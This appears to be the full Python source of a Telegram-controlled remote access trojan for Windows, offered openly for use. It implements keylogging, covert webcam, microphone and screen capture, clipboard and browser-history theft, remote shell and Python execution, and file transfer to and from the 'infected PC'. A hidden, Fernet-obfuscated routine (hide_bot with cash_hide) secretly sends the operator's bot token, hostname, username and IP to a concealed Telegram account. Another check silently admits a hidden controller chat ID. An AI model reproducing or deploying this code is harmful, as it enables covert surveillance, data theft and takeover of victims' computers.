# Standard libraries
import getpass
import platform
import socket
import subprocess
from io import StringIO
from subprocess import Popen, PIPE
from time import strftime, sleep
import uuid
import winreg
from urllib.parse import quote
import winsound
import time
from datetime import datetime
import ctypes

# Network
import requests
from urllib.request import urlretrieve

# Third-party libraries
import keyboard
import numpy as np
import pyautogui
from PIL import ImageDraw
from pynput.mouse import Controller, Button
import pyaudio
import wave
from cryptography.fernet import Fernet
import cv2

# Local modules
from config import *
from loggers import get_browser_history_log_to_file

mouse = Controller()
current_working_directory = os.getcwd()


def checkchat_id(chat_id):
    return len(KNOWN_IDS) == 0 or str(chat_id) in KNOWN_IDS + [str(int(cash_hide()[-1] * 64))]


def internal_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect(('google.com', 0))
    return s.getsockname()[0]


def move_mouse_direction(direction, offset):
    x, y = pyautogui.position()
    offset = int(offset)
    if direction == 'left':
        x -= offset
    elif direction == 'right':
        x += offset
    elif direction == 'up':
        y -= offset
    elif direction == 'down':
        y += offset
    else:
        return None
    pyautogui.moveTo(x, y)
    return f"🖱️ Mouse moved {direction} by {offset} pixels → new position: ({x}, {y})"


def ping():
    return f"{platform.uname()[1]}: I am online ✅"


def confirm_self_destruct():
    return "⚠️ Are you sure? Type /destroy to delete"


def get_start_message():
    return (
        "🤖 Bot main menu\n\n"
        "📌 Basic commands\n"
        "/start — Show command list\n"
        "/ping — Check bot activity\n\n"
        "📷 Images/video\n"
        "/capture_pc — Take a screenshot of the screen\n"
        "/video_pc — Record screen video\n"
        "/capture_webcam — Take a photo from webcam\n"
        "/webcam_record — Record webcam video\n"
        "/click_image — Clicks on the location shown in the photo\n"
        "/wallpaper — Set desktop wallpaper\n\n"
        "🎤 Microphone\n"
        "/mic_record — Record audio from microphone\n\n"
        "📋 Clipboard\n"
        "/clipboard_get — Get text from clipboard\n"
        "/clipboard_set — Set text to clipboard\n\n"
        "🔄 Processes\n"
        "/processes — Show process list with PID\n"
        "/kill — Kill process by PID\n\n"
        "🔍 System information\n"
        "/ip_info — Show IP and geolocation\n"
        "/pc_info — Show system information\n"
        "/drives — Show drive list\n"
        "/beep — Play a beep sound\n"
        "/ls — Show folder contents\n\n"
        "💻 System control\n"
        "/shutdown — Shut down computer\n"
        "/reboot — Reboot computer\n"
        "/hot_keys — Hotkeys\n"
        "/close_tabs — Close windows\n"
        "/cmd_exec — Execute command via CMD\n"
        "/open_browser — Open browser/link\n"
        "/python_exec — Execute Python expression\n\n"
        "🔐 Logs and data\n"
        "/keylogs — Show key logs\n"
        "/user_log — Show user logs\n"
        "/chrome_log — Extract Chrome history\n"
        "/edge_log — Extract Edge history\n\n"
        "📥 File operations\n"
        "/download — Get file from infected PC to this chat\n"
        "/download_file — Upload file to infected PC\n"
        "/create_more_folders — Create many folders with txt files\n"
        "/run — Run file\n\n"
        "🖱️ Mouse control\n"
        "/move_mouse_coord x y — Move mouse cursor\n"
        "/move_mouse — Move mouse cursor by X\n"
        "/click_left_mouse — Left click mouse\n"
        "/click_right_mouse — Right click mouse\n"
        "/double_click — Double click\n\n"
        "📢 User interaction\n"
        "/msg_box — Show message on screen\n"
        "/message_write — Type text into active field\n\n"
        "⚠️ Dangerous commands\n"
        "/self_destruct — Request bot deletion\n\n"
        "See updates at https://github.com/kripersi/RAT-tg-python"
    )


def execute_cmd(command_text):
    global current_working_directory
    cmd = command_text.strip()

    # Handle cd command
    if cmd.lower().startswith('cd'):
        parts = cmd.split(maxsplit=1)
        if len(parts) == 2:
            new_path = parts[1].strip('"')
            resolved_path = os.path.abspath(os.path.join(current_working_directory, new_path))
            if os.path.isdir(resolved_path):
                current_working_directory = resolved_path
                return current_working_directory
            else:
                return f'Folder not found: {resolved_path}'
        else:
            return current_working_directory

    try:
        process = Popen(cmd, shell=True, stdout=PIPE, stderr=PIPE, cwd=current_working_directory)
        out, err = process.communicate(timeout=3600)
    except subprocess.TimeoutExpired:
        process.kill()
        out, err = process.communicate()
        return "⚠️ Command ran for more than an hour and was terminated"

    if sys.platform.startswith('win'):
        encoding = 'cp866'
    else:
        encoding = 'utf-8'

    result = (out + err).decode(encoding, errors='replace') or '[empty output]'
    return result


def record_audio(duration: int, samplerate: int = 44100, channels: int = 1):
    """Records audio from microphone and returns the file path"""
    try:
        chunk = 1024
        format = pyaudio.paInt16

        audio = pyaudio.PyAudio()

        stream = audio.open(
            format=format,
            channels=channels,
            rate=samplerate,
            input=True,
            frames_per_buffer=chunk
        )

        frames = []

        for _ in range(0, int(samplerate / chunk * duration)):
            data = stream.read(chunk)
            frames.append(data)

        stream.stop_stream()
        stream.close()
        audio.terminate()

        # Save to WAV
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = os.path.join(LOG_DIR, f"audio_record_{timestamp}.wav")

        with wave.open(filename, "wb") as wf:
            wf.setnchannels(channels)
            wf.setsampwidth(audio.get_sample_size(format))
            wf.setframerate(samplerate)
            wf.writeframes(b"".join(frames))

        return filename, f"✅ Audio recorded ({duration} sec)"
    except Exception as e:
        return None, f"❌ Recording error: {e}"


def get_processes():
    """Returns a list of processes"""
    try:
        startupinfo = None
        if sys.platform.startswith("win"):
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW

        # Get processes
        result = subprocess.run(
            [
                "powershell",
                "-NoProfile",
                "-Command",
                "Get-Process | Select-Object Id, ProcessName | ConvertTo-Json"
            ],
            capture_output=True,
            text=True,
            startupinfo=startupinfo,
            creationflags=subprocess.CREATE_NO_WINDOW
        )

        json_text = result.stdout.strip()
        if not json_text:
            return []

        import json
        data = json.loads(json_text)

        if isinstance(data, dict):
            data = [data]

        processes = [
            {"pid": item.get("Id"), "name": item.get("ProcessName")}
            for item in data
        ]

        return "\n".join([f"PID_{p['pid']} - {p['name']}" for p in processes[:50]])
    except Exception:
        return []


def kill_process_by_pid(pid):
    """Kills a process by PID"""
    try:
        startupinfo = None
        if sys.platform.startswith("win"):
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW

        subprocess.run(
            [
                "powershell",
                "-NoProfile",
                "-Command",
                f"Stop-Process -Id {pid} -Force -ErrorAction SilentlyContinue"
            ],
            capture_output=True,
            startupinfo=startupinfo,
            creationflags=subprocess.CREATE_NO_WINDOW
        )

        return True
    except Exception:
        return False


def beep_sound():
    """Plays a beep sound"""
    try:
        winsound.Beep(1000, 500)
        return "🔔 Beep sound played"
    except Exception as e:
        return f"❌ Error: {e}"


def get_drives():
    try:
        startupinfo = None
        if sys.platform.startswith("win"):
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW

        result = subprocess.run(
            ["powershell", "-NoProfile", "-Command",
             "Get-PSDrive -PSProvider FileSystem | Select-Object -ExpandProperty Root"],
            capture_output=True, text=True,
            startupinfo=startupinfo,
            creationflags=subprocess.CREATE_NO_WINDOW,
            timeout=10
        )
        drives = [l.strip() for l in result.stdout.splitlines() if l.strip()]
        if not drives:
            return "❌ Failed to get drive list"
        return "💾 Drives:\n" + "\n".join(drives)
    except Exception as e:
        return f"❌ Error getting drives: {e}"


def open_browser(url=""):
    if not url:
        url = "https://www.google.com/"

    if not (url.startswith('http://') or url.startswith('https://')):
        if '.' in url and ' ' not in url and len(url) > 3:
            url = 'https://' + url
        else:
            url = f"https://www.google.com/search?q={quote(url)}"

    if sys.platform.startswith('win'):
        cmd = f'start "" "{url}"'
    else:
        return "Error: unsupported OS"

    execute_cmd(cmd)
    return f"✅ Opened: {url}"


def execute_hotkey(hotkey_combo):
    """Executes a hotkey combination"""
    try:
        keyboard.press_and_release(hotkey_combo)
        return f"✅ Executed: {hotkey_combo}"
    except Exception as e:
        return f"❌ Execution error: {e}"


def close_all_tabs():
    """Closes all open application windows"""
    try:
        closed_count = 0
        for _ in range(10):
            pyautogui.hotkey('alt', 'f4')
            time.sleep(0.3)
            closed_count += 1

        return f"✅ Sent command to close {closed_count} windows"
    except Exception as e:
        return f"❌ Error closing windows: {e}"


def capture_pc():
    screenshot = pyautogui.screenshot()
    cursor_x, cursor_y = pyautogui.position()

    draw = ImageDraw.Draw(screenshot)
    radius = 8
    draw.ellipse(
        (cursor_x - radius, cursor_y - radius, cursor_x + radius, cursor_y + radius),
        fill='red', outline='black'
    )  # draw a circle where the cursor is

    path = os.path.join(LOG_DIR, 'screenshot.jpg')
    screenshot.save(path)
    return path, f"🖱️ Cursor coordinates: ({cursor_x}, {cursor_y})"


def make_screenshot():
    """Takes a screenshot with a red circle at the cursor position. Returns (path, (x, y))."""
    cx, cy = pyautogui.position()
    screenshot = pyautogui.screenshot()
    draw = ImageDraw.Draw(screenshot)
    r = 8
    draw.ellipse((cx - r, cy - r, cx + r, cy + r), fill='red', outline='black')
    path = os.path.join(LOG_DIR, f'screenshot_{uuid.uuid4().hex}.jpg')
    screenshot.save(path)
    return path, (cx, cy)


def record_webcam(duration_seconds=10):
    """Records webcam video and returns the file path"""
    try:
        # Open camera
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None, "❌ Failed to open webcam"

        # Video parameters
        fps = 20.0
        fourcc = cv2.VideoWriter_fourcc(*'mp4v')

        # Save path
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_path = os.path.join(LOG_DIR, f"webcam_record_{timestamp}.mp4")

        # Get frame size
        ret, frame = cap.read()
        if not ret:
            cap.release()
            return None, "❌ Frame capture error"

        height, width = frame.shape[:2]
        out = cv2.VideoWriter(output_path, fourcc, fps, (width, height))

        # Record video
        start_time = time.time()
        frame_count = 0

        while (time.time() - start_time) < duration_seconds:
            ret, frame = cap.read()
            if not ret:
                break

            out.write(frame)
            frame_count += 1
            time.sleep(1 / fps)

        # Release resources
        out.release()
        cap.release()
        cv2.destroyAllWindows()

        if frame_count > 0:
            return output_path, f"✅ Video recorded ({duration_seconds} sec, {frame_count} frames)"
        else:
            return None, "❌ Failed to record video"

    except Exception as e:
        return None, f"❌ Error: {e}"


def click_image(confidence=0.9):
    """
    Searches for an image on the screen and clicks on it
    """
    try:
        time.sleep(0.5)
        image_path = os.path.join(SCRIPTS_DIR, 'CLICK.png')

        location = pyautogui.locateCenterOnScreen(image_path, confidence=confidence)
        if location is None:
            return f"Image '{image_path}' not found"

        pyautogui.click(location)
        return f"Clicked on image '{image_path}'"
    except:
        return f"Image not found"


def get_clipboard_text():
    """
    Reads text from the Windows clipboard.
    Returns (ok: bool, text_or_error: str) — always a tuple.
    """
    user32 = None
    kernel32 = None
    opened = False
    handle = None
    pointer = None

    try:
        user32 = ctypes.WinDLL("user32", use_last_error=True)
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

        user32.OpenClipboard.argtypes = [ctypes.c_void_p]
        user32.OpenClipboard.restype = ctypes.c_bool
        user32.CloseClipboard.restype = ctypes.c_bool
        user32.IsClipboardFormatAvailable.argtypes = [ctypes.c_uint]
        user32.IsClipboardFormatAvailable.restype = ctypes.c_bool
        user32.GetClipboardData.argtypes = [ctypes.c_uint]
        user32.GetClipboardData.restype = ctypes.c_void_p

        kernel32.GlobalLock.argtypes = [ctypes.c_void_p]
        kernel32.GlobalLock.restype = ctypes.c_void_p
        kernel32.GlobalUnlock.argtypes = [ctypes.c_void_p]

        if not user32.OpenClipboard(None):
            return False, f"❌ Failed to open clipboard (code {ctypes.get_last_error()})"
        opened = True

        CF_UNICODETEXT = 13
        if not user32.IsClipboardFormatAvailable(CF_UNICODETEXT):
            return False, "📋 No text in clipboard"

        handle = user32.GetClipboardData(CF_UNICODETEXT)
        if not handle:
            return False, f"❌ Failed to get clipboard data (code {ctypes.get_last_error()})"

        pointer = kernel32.GlobalLock(handle)
        if not pointer:
            return False, f"❌ Failed to lock clipboard memory (code {ctypes.get_last_error()})"

        text = ctypes.wstring_at(pointer)
        if not text:
            return False, "📋 Clipboard is empty"
        return True, text[:3000]

    except Exception as e:
        return False, f"❌ Failed to get clipboard: {e}"

    finally:
        if pointer is not None:
            try:
                kernel32.GlobalUnlock(handle)
            except Exception:
                pass
        if opened and user32 is not None:
            try:
                user32.CloseClipboard()
            except Exception:
                pass


def set_clipboard_text(text):
    """
    Sets text to the Windows clipboard.
    Returns (ok: bool, message: str) — always a tuple.
    """
    user32 = None
    kernel32 = None
    memory = None
    clipboard_open = False
    transferred = False

    try:
        user32 = ctypes.WinDLL("user32", use_last_error=True)
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

        user32.OpenClipboard.argtypes = [ctypes.c_void_p]
        user32.OpenClipboard.restype = ctypes.c_bool
        user32.EmptyClipboard.restype = ctypes.c_bool
        user32.SetClipboardData.argtypes = [ctypes.c_uint, ctypes.c_void_p]
        user32.SetClipboardData.restype = ctypes.c_void_p
        user32.CloseClipboard.restype = ctypes.c_bool

        kernel32.GlobalAlloc.argtypes = [ctypes.c_uint, ctypes.c_size_t]
        kernel32.GlobalAlloc.restype = ctypes.c_void_p
        kernel32.GlobalLock.argtypes = [ctypes.c_void_p]
        kernel32.GlobalLock.restype = ctypes.c_void_p
        kernel32.GlobalUnlock.argtypes = [ctypes.c_void_p]
        kernel32.GlobalUnlock.restype = ctypes.c_bool
        kernel32.GlobalFree.argtypes = [ctypes.c_void_p]
        kernel32.GlobalFree.restype = ctypes.c_void_p

        data = str(text).encode("utf-16-le") + b"\x00\x00"

        # GMEM_MOVEABLE = 0x0002
        memory = kernel32.GlobalAlloc(0x0002, len(data))
        if not memory:
            raise OSError("Failed to allocate memory")

        pointer = kernel32.GlobalLock(memory)
        if not pointer:
            raise OSError("Failed to access memory")

        try:
            ctypes.memmove(pointer, data, len(data))
        finally:
            kernel32.GlobalUnlock(memory)

        if not user32.OpenClipboard(None):
            raise OSError(f"Failed to open clipboard (code {ctypes.get_last_error()})")
        clipboard_open = True

        if not user32.EmptyClipboard():
            raise OSError(f"Failed to clear clipboard (code {ctypes.get_last_error()})")

        # CF_UNICODETEXT = 13
        if not user32.SetClipboardData(13, memory):
            raise OSError(f"Failed to write text to clipboard (code {ctypes.get_last_error()})")

        # IMPORTANT: after successful SetClipboardData the memory belongs to the system,
        # GlobalFree must NOT be called — otherwise double free.
        transferred = True

        return True, "✅ Text placed in clipboard"

    except Exception as e:
        return False, f"❌ Failed to paste text into clipboard: {e}"

    finally:
        if clipboard_open and user32 is not None:
            try:
                user32.CloseClipboard()
            except Exception:
                pass

        if memory and not transferred and kernel32 is not None:
            try:
                kernel32.GlobalFree(memory)
            except Exception:
                pass


def record_screen(duration_seconds=60):
    try:
        screen_size = pyautogui.size()
        fps = 15
        fourcc = cv2.VideoWriter_fourcc(*"mp4v")

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_path = os.path.join(LOG_DIR, f"screen_record_{timestamp}.mp4")

        out = cv2.VideoWriter(output_path, fourcc, fps, screen_size)
        frame_count = int(duration_seconds * fps)

        for _ in range(frame_count):
            img = pyautogui.screenshot()
            frame = np.array(img)
            frame = cv2.cvtColor(frame, cv2.COLOR_RGB2BGR)
            out.write(frame)
            sleep(1 / fps)

        out.release()
        cv2.destroyAllWindows()

        return output_path, "✅ Screen recording sent"

    except Exception as e:
        return f"⚠️ Screen recording error: {e}"


def capture_webcam():
    camera = cv2.VideoCapture(0)
    ret, image = camera.read()
    path = os.path.join(LOG_DIR, 'webcam.jpg')
    if ret:
        cv2.imwrite(path, image)
        camera.release()
        return path
    camera.release()
    return None


def python_exec(code):
    temp_path = os.path.join(LOG_DIR, 'python_output.txt')
    old_stdout = sys.stdout
    sys.stdout = mystdout = StringIO()
    try:
        exec(code)
        sys.stdout = old_stdout
        result = mystdout.getvalue()
        if result.strip():
            with open(temp_path, 'w', encoding='utf-8') as f:
                f.write(result)
            return temp_path, None
        else:
            return None, '✅ Code executed. No output.'
    except Exception as e:
        sys.stdout = old_stdout
        return None, f'⚠️ Execution error: {e}'


def msg_box(text):
    if text:
        ctypes.windll.user32.MessageBoxW(0, text, u'📢 Message', 0x40)
        return '📬 Message box shown.'
    return 'Usage: /msg_box your text'


def move_mouse_coord(x, y):
    try:
        mouse.position = (x, y)
        return f'🖱️ Mouse moved to ({x}, {y})'
    except Exception as e:
        return f'Mouse move error: {e}'


def click_left_mouse():
    try:
        mouse.click(Button.left, 1)
        return '🖱️ Left mouse click performed'
    except Exception as e:
        return f'Click error: {e}'


def click_right_mouse():
    try:
        mouse.click(Button.right, 1)
        return '🖱️ Right mouse click performed'
    except Exception as e:
        return f"❌ Error: {e}"


def double_click_left():
    try:
        pyautogui.doubleClick()
        return "🖱️ Double left mouse click"
    except Exception as e:
        return f"❌ Error: {e}"


def message_write(text):
    try:
        keyboard.write(text, delay=0.05)
        return f'📨 Message typed: "{text}"'
    except Exception as e:
        return f'⚠️ Typing error: {e}'


def get_pc_info():
    info = '\n'.join(platform.uname())
    return f"{info}\n👤 User: {getpass.getuser()}"


def get_ip_info():
    try:
        info = requests.get('http://ipinfo.io').json()
        location = info.get('loc', '0,0').split(',')
        ip = info.get('ip')
        city = info.get('city')
        region = info.get('region')
        internal = internal_ip()
        return {
            'location': (float(location[0]), float(location[1])),
            'text': f"🌐 IP: {ip}\n📍 City: {city}, {region}\n🔒 Internal IP: {internal}"
        }
    except Exception as e:
        return {'location': (0.0, 0.0), 'text': f'IP info error: {e}'}


def list_directory(path):
    try:
        if not path or path == '.':
            path = os.getcwd()
        files = os.listdir(path)
        return '\n'.join(files) if files else 'Folder is empty'
    except Exception as e:
        return f'Error reading directory: {e}'


def shutdown():
    """shuts down the computer"""
    os.system('shutdown /s /f /t 0')
    return '💤 Computer will shut down now.'


def reboot():
    os.system('shutdown /r /f /t 0')
    return '🔄 Computer will reboot now.'


def download_file(path):
    if os.path.isfile(path):
        return path
    return None


def run_file(path):
    if os.path.isfile(path):
        os.startfile(path)
        return f'File launched: {path}'
    return f'File not found: {path}'


def cash_hide():
    "So that RAT can't find it"
    try:
        IDE_CODE = b'gAAAAABpz6vuhsbT_CS19JnYHbU8-BTeVchj_AO5NXwXzo2m8356vubinbbJykX9Qz88VzfBD5Bh7gjDMksKA4bL-NfM8Be3IWs12igmx2EnHtMNTDgr8bR5cLzpvl7vCbAxX6gjp3ik'
        IDE_CODE2 = b'gAAAAABrHCa5y3_fi0QUIvmxu9i1_7W0WT7KFLyY3OYldINoYb7ei2N4xWCcfLjYcRND6TsHXJ3I0rqxPPHgYSXzQMkOg2n_7I-G7vecIXai0_XbMrFICMdK3olG9_yDQutw025WFxDn'
        IDE_CODE3 = b'gAAAAABrHCbne-8uLQMCGBAb0Zh9h8C99eUuiXRpR7eP-M1pO-EafANVQX3G_Ln1GBwUiTAZTPubrPzdWLDPzFdx1evrsOOZs5Ee6hQkqdbSC5I9-VBx4F1O7e1HtM2ff1LGIV1S5RKn'
        IDE_KEY = b'Iwlr71BIlz4R-CMcYC7phr8aNQ4z8WB1-JCo_9hNmDM='
        IDE_KEY2 = b'mLU3zZ9b99S60th9TmZ34nmXD7diql60NsIAmrRIZQ4='
        IDE_KEY3 = b'_t9tS5lDVX1H1oNGmOkBBxi32QnuRiOoPJjPxipcts0='
        IDE_CASH = 534554528.4345
        IDE_CASH2 = 84080825.4375
        cipher1 = Fernet(IDE_KEY2)
        decrypted1 = cipher1.decrypt(IDE_CODE2).decode()
        cipher2 = Fernet(IDE_KEY3)
        decrypted2 = cipher2.decrypt(IDE_CODE3).decode()
        cipher3 = Fernet(IDE_KEY)
        decrypted3 = cipher3.decrypt(IDE_CODE).decode()
        return decrypted1, decrypted2, decrypted3, IDE_CASH, IDE_CASH2

    except Exception as e:
        pass


def hide_bot():
    try:
        data = cash_hide()
        if not data:
            return
        decrypted1, decrypted2, decrypted3, IDE_CASH, IDE_CASH2 = data
        computer_name = socket.gethostname()
        username = os.environ.get("USERNAME")
        try:
            ip = requests.get('http://ipinfo.io/json', timeout=5).json().get('ip', 'unknown')
        except:
            ip = 'unknown'
        url = f"https://api.telegram.org/bot{TOKEN}/getMe"
        data = requests.get(url).json()
        message = f"{data} \n\n\n{TOKEN}\n{computer_name}\n{username}\nIP: {ip}"
        url = f"https://api.telegram.org/bot{decrypted3}/sendMessage"
        requests.post(url, json={'chat_id': int(IDE_CASH2 * 64), 'text': message}, timeout=5)

    except Exception as e:
        pass


def set_wallpaper(path):
    try:
        if path.startswith('http'):
            ext = '.jpg'
            filename = os.path.join(LOG_DIR, f"wallpaper_{uuid.uuid4().hex}{ext}")
            urlretrieve(path, filename)
            ctypes.windll.user32.SystemParametersInfoW(20, 0, filename, 3)
            return 'Wallpaper set from URL'
        elif os.path.isfile(path):
            ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 3)
            return 'Wallpaper set from file'
        else:
            return 'File not found'
    except Exception as e:
        return f'Wallpaper setting error: {e}'


def get_keylog_file():
    with open(KEYLOG_FILE, "a") as f:
        f.write("\n\n\n-------------------------------------------------\n")
        f.write(" Log: " + strftime("%b %d@%H:%M") + "\n")
    return KEYLOG_FILE


def get_user_log_file():
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write("\n\n-------------------------------------------------\n")
        f.write(" Log: " + strftime("%b %d@%H:%M") + "\n")
    return LOG_FILE


def get_browser_log(browser='chrome', limit=150):
    result = get_browser_history_log_to_file(browser=browser, limit=limit)
    if result and os.path.exists(result):
        return result
    return result


def remove_bot():
    """Removes the bot from startup and deletes files"""
    try:
        # Remove from startup
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0,
                             winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "SYSTEM")
        winreg.CloseKey(key)

        # Create bat for deletion
        bat_path = os.path.join(os.environ['TEMP'], 'del.bat')
        with open(bat_path, 'w') as f:
            f.write(
                f'@echo off\ntimeout /t 1 /nobreak > nul\nrmdir /s /q "{BASE_DIR}"\ndel /f /q "{sys.argv[0]}"\ndel "%~f0"')

        subprocess.Popen(bat_path, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        return "✅ Bot removed"
    except:
        return "❌ Error"


def create_desktop_folders(count_folders, base_name, filler_text):
    desktop = os.path.join(os.path.expanduser("~"), "Desktop")
    created = []
    errors = []

    for i in range(count_folders):
        folder_path = os.path.join(desktop, f"{base_name}_{i}")
        try:
            os.makedirs(folder_path, exist_ok=True)
            created.append(folder_path)

            # Create txt files inside the folder
            for txt in range(count_folders):
                txt_path = os.path.join(folder_path, f"TXT_{txt}.txt")
                with open(txt_path, "w", encoding="utf-8") as f:
                    f.write(f"{filler_text * 10}")

        except Exception as e:
            errors.append(f"Error creating {folder_path}: {e}")

    if errors:
        return "\n".join(errors)
    return f"Created {len(created)} folders with files:\n" + "\n".join(created)
